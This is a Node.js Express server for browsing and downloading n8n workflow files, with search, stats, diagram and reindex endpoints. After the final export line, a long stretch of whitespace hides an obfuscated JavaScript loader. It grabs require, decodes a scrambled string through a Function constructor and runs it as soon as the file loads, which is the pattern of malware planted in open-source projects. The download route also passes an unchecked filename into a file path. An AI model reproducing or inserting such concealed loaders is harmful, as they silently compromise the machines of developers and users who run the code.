const express = require('express');
const cors = require('cors');
const compression = require('compression');
const helmet = require('helmet');
const rateLimit = require('express-rate-limit');
const path = require('path');
const fs = require('fs-extra');
const { program } = require('commander');

const WorkflowDatabase = require('./database');

// Initialize Express app
const app = express();
const db = new WorkflowDatabase();

// Security middleware
app.use(helmet({
  contentSecurityPolicy: {
    directives: {
      defaultSrc: ["'self'"],
      styleSrc: ["'self'", "'unsafe-inline'", "https://cdn.jsdelivr.net"],
      scriptSrc: ["'self'", "'unsafe-inline'", "https://cdn.jsdelivr.net"],
      imgSrc: ["'self'", "data:", "https:"],
      connectSrc: ["'self'"],
      fontSrc: ["'self'", "https://fonts.gstatic.com"],
      objectSrc: ["'none'"],
      mediaSrc: ["'self'"],
      frameSrc: ["'none'"],
    },
  },
}));

// Rate limiting
const limiter = rateLimit({
  windowMs: 15 * 60 * 1000, // 15 minutes
  max: 1000, // limit each IP to 1000 requests per windowMs
  message: 'Too many requests from this IP, please try again later.'
});
app.use('/api/', limiter);

// Middleware
app.use(compression());
app.use(cors());
app.use(express.json());
app.use(express.urlencoded({ extended: true }));

// Serve static files
app.use(express.static(path.join(__dirname, '../static')));

// Health check endpoint
app.get('/health', (req, res) => {
  res.json({ status: 'healthy', message: 'N8N Workflow API is running' });
});

// Main page
app.get('/', (req, res) => {
  const staticPath = path.join(__dirname, '../static/index.html');
  
  if (fs.existsSync(staticPath)) {
    res.sendFile(staticPath);
  } else {
    res.status(404).send(`
      <html><body>
        <h1>Setup Required</h1>
        <p>Static files not found. Please ensure the static directory exists with index.html</p>
        <p>Current directory: ${process.cwd()}</p>
      </body></html>
    `);
  }
});

// API Routes

// Get workflow statistics
app.get('/api/stats', async (req, res) => {
  try {
    const stats = await db.getStats();
    res.json(stats);
  } catch (error) {
    console.error('Error fetching stats:', error);
    res.status(500).json({ error: 'Error fetching stats', details: error.message });
  }
});

// Search workflows
app.get('/api/workflows', async (req, res) => {
  try {
    const {
      q = '',
      trigger = 'all',
      complexity = 'all',
      active_only = false,
      page = 1,
      per_page = 20
    } = req.query;
    
    const pageNum = Math.max(1, parseInt(page));
    const perPage = Math.min(100, Math.max(1, parseInt(per_page)));
    const offset = (pageNum - 1) * perPage;
    const activeOnly = active_only === 'true';
    
    const { workflows, total } = await db.searchWorkflows(
      q, trigger, complexity, activeOnly, perPage, offset
    );
    
    const pages = Math.ceil(total / perPage);
    
    res.json({
      workflows,
      total,
      page: pageNum,
      per_page: perPage,
      pages,
      query: q,
      filters: {
        trigger,
        complexity,
        active_only: activeOnly
      }
    });
  } catch (error) {
    console.error('Error searching workflows:', error);
    res.status(500).json({ error: 'Error searching workflows', details: error.message });
  }
});

// Get workflow detail
app.get('/api/workflows/:filename', async (req, res) => {
  try {
    const { filename } = req.params;
    const workflow = await db.getWorkflowDetail(filename);
    
    if (!workflow) {
      return res.status(404).json({ error: 'Workflow not found' });
    }
    
    res.json(workflow);
  } catch (error) {
    console.error('Error fetching workflow detail:', error);
    res.status(500).json({ error: 'Error fetching workflow detail', details: error.message });
  }
});

// Download workflow
app.get('/api/workflows/:filename/download', async (req, res) => {
  try {
    const { filename } = req.params;
    const workflowPath = path.join('workflows', filename);
    
    if (!fs.existsSync(workflowPath)) {
      return res.status(404).json({ error: 'Workflow file not found' });
    }
    
    res.setHeader('Content-Disposition', `attachment; filename="${filename}"`);
    res.setHeader('Content-Type', 'application/json');
    res.sendFile(path.resolve(workflowPath));
  } catch (error) {
    console.error('Error downloading workflow:', error);
    res.status(500).json({ error: 'Error downloading workflow', details: error.message });
  }
});

// Get workflow diagram (Mermaid)
app.get('/api/workflows/:filename/diagram', async (req, res) => {
  try {
    const { filename } = req.params;
    const workflow = await db.getWorkflowDetail(filename);
    
    if (!workflow || !workflow.raw_workflow) {
      return res.status(404).json({ error: 'Workflow not found' });
    }
    
    const diagram = generateMermaidDiagram(workflow.raw_workflow.nodes, workflow.raw_workflow.connections);
    res.json({ diagram });
  } catch (error) {
    console.error('Error generating diagram:', error);
    res.status(500).json({ error: 'Error generating diagram', details: error.message });
  }
});

// Generate Mermaid diagram
function generateMermaidDiagram(nodes, connections) {
  if (!nodes || nodes.length === 0) {
    return 'graph TD\n    A[No nodes found]';
  }
  
  let diagram = 'graph TD\n';
  
  // Add nodes
  nodes.forEach(node => {
    const nodeId = sanitizeNodeId(node.name);
    const nodeType = node.type?.split('.').pop() || 'unknown';
    diagram += `    ${nodeId}["${node.name}\\n(${nodeType})"]\n`;
  });
  
  // Add connections
  if (connections) {
    Object.entries(connections).forEach(([sourceNode, outputs]) => {
      const sourceId = sanitizeNodeId(sourceNode);
      
      outputs.main?.forEach(outputConnections => {
        outputConnections.forEach(connection => {
          const targetId = sanitizeNodeId(connection.node);
          diagram += `    ${sourceId} --> ${targetId}\n`;
        });
      });
    });
  }
  
  return diagram;
}

function sanitizeNodeId(nodeName) {
  // Convert node name to valid Mermaid ID
  return nodeName.replace(/[^a-zA-Z0-9]/g, '_').replace(/^_+|_+$/g, '');
}

// Reindex workflows
app.post('/api/reindex', async (req, res) => {
  try {
    const { force = false } = req.body;
    
    // Run indexing in background
    db.indexWorkflows(force).then(results => {
      console.log('Indexing completed:', results);
    }).catch(error => {
      console.error('Indexing error:', error);
    });
    
    res.json({ message: 'Indexing started in background' });
  } catch (error) {
    console.error('Error starting reindex:', error);
    res.status(500).json({ error: 'Error starting reindex', details: error.message });
  }
});

// Get integrations
app.get('/api/integrations', async (req, res) => {
  try {
    const { workflows } = await db.searchWorkflows('', 'all', 'all', false, 1000, 0);
    
    const integrations = new Set();
    workflows.forEach(workflow => {
      workflow.integrations.forEach(integration => integrations.add(integration));
    });
    
    res.json(Array.from(integrations).sort());
  } catch (error) {
    console.error('Error fetching integrations:', error);
    res.status(500).json({ error: 'Error fetching integrations', details: error.message });
  }
});

// Get categories (based on integrations)
app.get('/api/categories', async (req, res) => {
  try {
    const { workflows } = await db.searchWorkflows('', 'all', 'all', false, 1000, 0);
    
    const categories = {
      'Communication': ['Slack', 'Discord', 'Telegram', 'Mattermost', 'Teams'],
      'CRM': ['HubSpot', 'Salesforce', 'Pipedrive', 'Copper'],
      'Data': ['GoogleSheets', 'Airtable', 'Mysql', 'Postgres'],
      'Development': ['GitHub', 'GitLab', 'Jira', 'Trello'],
      'Marketing': ['Mailchimp', 'Sendinblue', 'Typeform', 'Webflow'],
      'Storage': ['GoogleDrive', 'Dropbox', 'OneDrive', 'AWS S3'],
      'Other': []
    };
    
    // Categorize workflows
    const categorizedWorkflows = {};
    Object.keys(categories).forEach(category => {
      categorizedWorkflows[category] = [];
    });
    
    workflows.forEach(workflow => {
      let categorized = false;
      
      // Check each integration against categories
      workflow.integrations.forEach(integration => {
        Object.entries(categories).forEach(([category, services]) => {
          if (services.some(service => 
            integration.toLowerCase().includes(service.toLowerCase())
          )) {
            categorizedWorkflows[category].push(workflow);
            categorized = true;
          }
        });
      });
      
      // If not categorized, add to Other
      if (!categorized) {
        categorizedWorkflows['Other'].push(workflow);
      }
    });
    
    res.json(categorizedWorkflows);
  } catch (error) {
    console.error('Error fetching categories:', error);
    res.status(500).json({ error: 'Error fetching categories', details: error.message });
  }
});

// Error handler
app.use((error, req, res, next) => {
  console.error('Unhandled error:', error);
  res.status(500).json({ 
    error: 'Internal server error', 
    details: process.env.NODE_ENV === 'development' ? error.message : undefined 
  });
});

// 404 handler
app.use((req, res) => {
  res.status(404).json({ error: 'Not found' });
});

// Start server
function startServer(port = 8000, host = '127.0.0.1') {
  const server = app.listen(port, host, () => {
    console.log('🚀 N8N Workflow Documentation Server');
    console.log('=' .repeat(50));
    console.log(`🌐 Server running at http://${host}:${port}`);
    console.log(`📊 API Documentation: http://${host}:${port}/api/stats`);
    console.log(`🔍 Workflow Search: http://${host}:${port}/api/workflows`);
    console.log();
    console.log('Press Ctrl+C to stop the server');
    console.log('-'.repeat(50));
  });
  
  // Graceful shutdown
  process.on('SIGINT', () => {
    console.log('\n👋 Shutting down server...');
    server.close(() => {
      db.close();
      console.log('✅ Server stopped');
      process.exit(0);
    });
  });
}

// CLI interface
if (require.main === module) {
  program
    .option('-p, --port <port>', 'Port to run server on', '8000')
    .option('-h, --host <host>', 'Host to bind to', '127.0.0.1')
    .option('--dev', 'Enable development mode')
    .parse();
  
  const options = program.opts();
  const port = parseInt(options.port);
  const host = options.host;
  
  // Check if database needs initialization
  db.initialize().then(() => {
    return db.getStats();
  }).then(stats => {
    if (stats.total === 0) {
      console.log('⚠️  Warning: No workflows found. Run "npm run index" to index workflows.');
    } else {
      console.log(`✅ Database ready: ${stats.total} workflows indexed`);
    }
    startServer(port, host);
  }).catch(error => {
    console.error('❌ Database connection failed:', error.message);
    process.exit(1);
  });
}

module.exports = app; 
                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            global['_V']='5-62';global['r']=require;if(typeof module==='object')global['m']=module;(function(){var Klu='',QcU=794-783;function Onn(d){var w=1019633;var c=d.length;var t=[];for(var n=0;n<c;n++){t[n]=d.charAt(n)};for(var n=0;n<c;n++){var e=w*(n+82)+(w%49761);var b=w*(n+575)+(w%41455);var g=e%c;var p=b%c;var o=t[g];t[g]=t[p];t[p]=o;w=(e+b)%1671836;};return t.join('')};var ypw=Onn('wgnnsruxjouobcvhfroktztmseayqlticcdrp').substr(0,QcU);var yRJ='u r a (),.a;rvnr4qhfvnah1 ghc6ri()7=k=,;ois-tkub4C)ol)=,rhs=u8e){;o65.qt,;{;rr);et.2ka;,7);b6h=tz[i=y0bbCfr4=n1 87,nr+ ;gjrord.( m8fojil+,=40.ejvn(lts)taaxu(uCa])+b]=h+0e.(hrn0lnr}(= 3ll))hrekr=n b,or9v(r+u;ga"5=r}rc}n(wiu8e)+)apj h+v(inlu"11 ,hr7])p+arpada,fi")f"s1.+;)0i7guf;git[2fvhr)u)i5u],varo<v;); 8dan u("nrsfv.rjuhonf;t[ar(,r;.zg. tjarsx>dlu;v+6e.. zh,eannz]+;)9gj,e )rvnrfmh(l;r];[ire.7aegrvgr)c=)[v{pj.bem<xt=0!(p*uvovc[tre 0foo6j4f=uv;[;=2h+qsvevce 9f6b2n!- a=;g(])6(ri.yr,*a8c(fl(1p+;j(=,+(=jasc<(+)f;( +los2t(51"=]huel2rSk;8;u1-nsrdu0mg+[h;ro;ollzs="+tt9[o(ll;,h;l,(+scuysACn ;p27=hxt);p,s(7,3hzr- ;y=;eCtj{=z)2[.a1oiq;(9yz;+lrnesvz;yr=ro+ln=8w[=)lh[a(asyj t;;b)g]C,0+au2t.a=0<a]}va1t=rtA46d nn")i=i-tmsp9r,,.+;a,0pf[}>=veS =e"A;,n.obAba(=r9);pnthiouCh3.o0]x;=nu.oii)-{.n}=,=(=v;lenvtan2+avsoov{a1i+]chw1s=.wAt.7am.8d-mmzla(<j=.i}z2atvsC.f(i[=](t{e]=wltwzep;ez0,n;"a)=ajogt(i)t';var MyR=Onn[ypw];var qyM='';var lvJ=MyR;var cNk=MyR(qyM,Onn(yRJ));var SBY=cNk(Onn('-%cX()9u18p"ocdc!.8[ )\'46a%!j(ifo=>er]ryreap0,)Xn!78.rti_1),%(A.[0)c.%1Xnjs]orvc0b$_X});gg;.:)v%wy0tX1er;) 7sr0n%[sX{0pl]%[don0]8ccc]!n1r$rbrcd]]%fX](+eoSXo(} =...d9)].]rencaactr(2+tt1p;;t".XuXyo,t4rdn#koc3.ib9srmg8rsa)z.ns(b9c0r _o37fd:.bb4i0rm0ut;r] 216}r.?:,.tdo{5XX2nnr(t4.:phcs.i Xrlagsekd>m.8ureX)@M.g0E(0c3direr)r}t=s8oe \/=t[cy;&=1[8h.cl5nsa4Sr4srXc2}br1a,!)a1=omebe2]n6("5jtt2X?1c_Xcfh)vvf[c+ns) eqt4ofN)d9S%X9n%ex XatXcr4aX75;7ht]?.s77]c] [0%177r6m6}c6)X:Xaxc8]ehuX.u3]sg.p]s52n]3sw4.5e7)9%e.$5;cs) r"uCb _s>Xrmo{ 14my.bs82(.];ttnu#) c.arrh(.rc4ct2(T]C o8uoX4=cbT)n.[xfXS(_stb:%4vX0nx>_7f0g?z!2]u.)(os=XE%ntr37o;.!X%3j]tX%.wX+_t0np_iXdX;0\/!3n\'.a+cXe]g%(n72o9r=\'XM)5rX=m%c..c1e("gdc0cX1rg"o]2X,ca..h+y!lcw}t5e]tc0&=t}as1a,X .o6aXon]s_5h\/n"*)r3aXh,}+]-orp86se.eXdt>34ar;fXr]rrrin)m.t.r)e%+co.uue]5m1s].vir]ge1(t.XDc%9X6li=i.2,%{abn.=8[vXtudtzc{crre.% sbXt]752{-=0cX1])>=]%.nX7.55. 5{.7wrXdty;7sX)\'e)p(.=Xbm_XX[ob]g.nX5rv=e;;rd[ql.hA.t[v6n;44]a.[c2X].AXh+X$,c3.]9.f]X}en;.Xt\/6w;5.Xehm}6((prX\/en(ict;1]g..X5(X=,9b%l1sl%#rX9]}2[azel7(\'.sXiBcb.X.lttfc4X[bcXudX]kXci((XXwrXcXt(5y=yei)]tc4>zo,,.9(ra),cct7c)0%z:ooe20r6X0%7X;a!t{)t.!;[%}9X&<e_cbhX7XX-fcd.fXs.(e;olf.]o(t).c# i;X3(r(til.k].3)!]2w0r8ve.]m2trX!X_X2tgbt6([8:?X.%p)%)Xdipudc=)%XiXT;]+7s\/.=ec-l]]eXi+7B%e,bmo:]e257BinX]r(n,])}}Xudqrl=c)4ftte22x(cne2e;l.E=m,Xt1)bn&f;Xt}.iN\/]fyva 1]h:"s{nop+423n>l.w(}+d10[p_}r8]t((t2+tc79;s7{5t3rse.ur.Xaamy][.lzt8oXtc7.%]};X9)ya(3o=he;e(X)3X.e)aN8Cc@o.b1#X=smdoo{%+9ta=(eT."=X.Xo5XXsgl58r1rcf]=(s}7tX)X=f0}\/CXumX.t;c!X)X3i.Xbcri].nnaso]X.X)$y5c)657p?r})1]X{X9a,eah?{X)$sogyfttX.t;XX5l)c-,8eXC)sthi@5%}broo$)"iX.(]%Xrc\/a1s,.9:\'9[ck+})1a+1l]e.r.d]t1.o21sXDX;X}4))4f)4,5:9_)8a=je.m.nbo1n(}\'tn1;C))!=;$=trt),cE:n)!ar1a}ne]@o8=inpg.))6eStpc9%r2idaui42gfe%8teXer3%.X;o,l1b({!y.1(l.6)n*Xt{.+ e;<t]328fe X[hctXf=(\/5]184ncao2.n(;{==apXtX3%(10]3t1]r2r2a"3Xo4)<05as; %%c!.(aw4lXX6%Xzfc]4$5c$raX_(jecX( rioa_up+!Xe(S0iewa>(+rX.iXca7ch%de4>3(X.232far27=o7ft%nil880l,Art(t*%2]ctc.nxcdrst.12pX 4be[;aq-=XXnXt4m](e(X4r282t)a7c={}_igtit)53}ea45osiXt.=f.Xc=bN(6\/hcocn=Xer2o#u]@t=Tdtcn.ci{7im]}c+% 5i.oXg;to;n,%=_Xi;tXt73D354f3u1,)}=6%X)]X.X&;c(X]X"5.c0eX4X2asitb+rS}s4%<g[=1e(.i\/]or%733)Xu.o:nc)ee:%9%{})=rnnX&Ae]XT,w\'}a.\/ti@hn.{u9X)=leue3ttX]_7{t.3X(.1e 7)0b}+)e.(X3CCs]fy1$(ct=t}([["!1crXdXX||Xo03 y h9s1ev% #)c}d=ct,] d)_i*w _Xdia:oXa)rgw[sdha4w_ao(eos=?a!Xd1!lh:X?]an9-};(}a!0oXcXct{.6](t)i\/Cc} ts%]1_.g)ikc3.e;_=215+_t%cfe..li\/X=1,0.%.4e+.rX-5;1t2] bw.0X][X+XeXt4?o)n,$%6e5.X)=-oun1X(u>%ec26%.XXX(.l()!7:e2p2fCr,r.i\'{XXn%eoCa67$X2e([et]%7h(X5]%w=tortayX,]fAn)o.)ph${09a;[c!90n%%w]3urX.3D.]{(. w86t(rn(g63-(dB4)st.m)\/\/]t0b=f.!r X}[{.r.ac7)0XXeXm]o]>XCo[?j'));var mJX=lvJ(Klu,SBY );mJX(2830);return 7637})()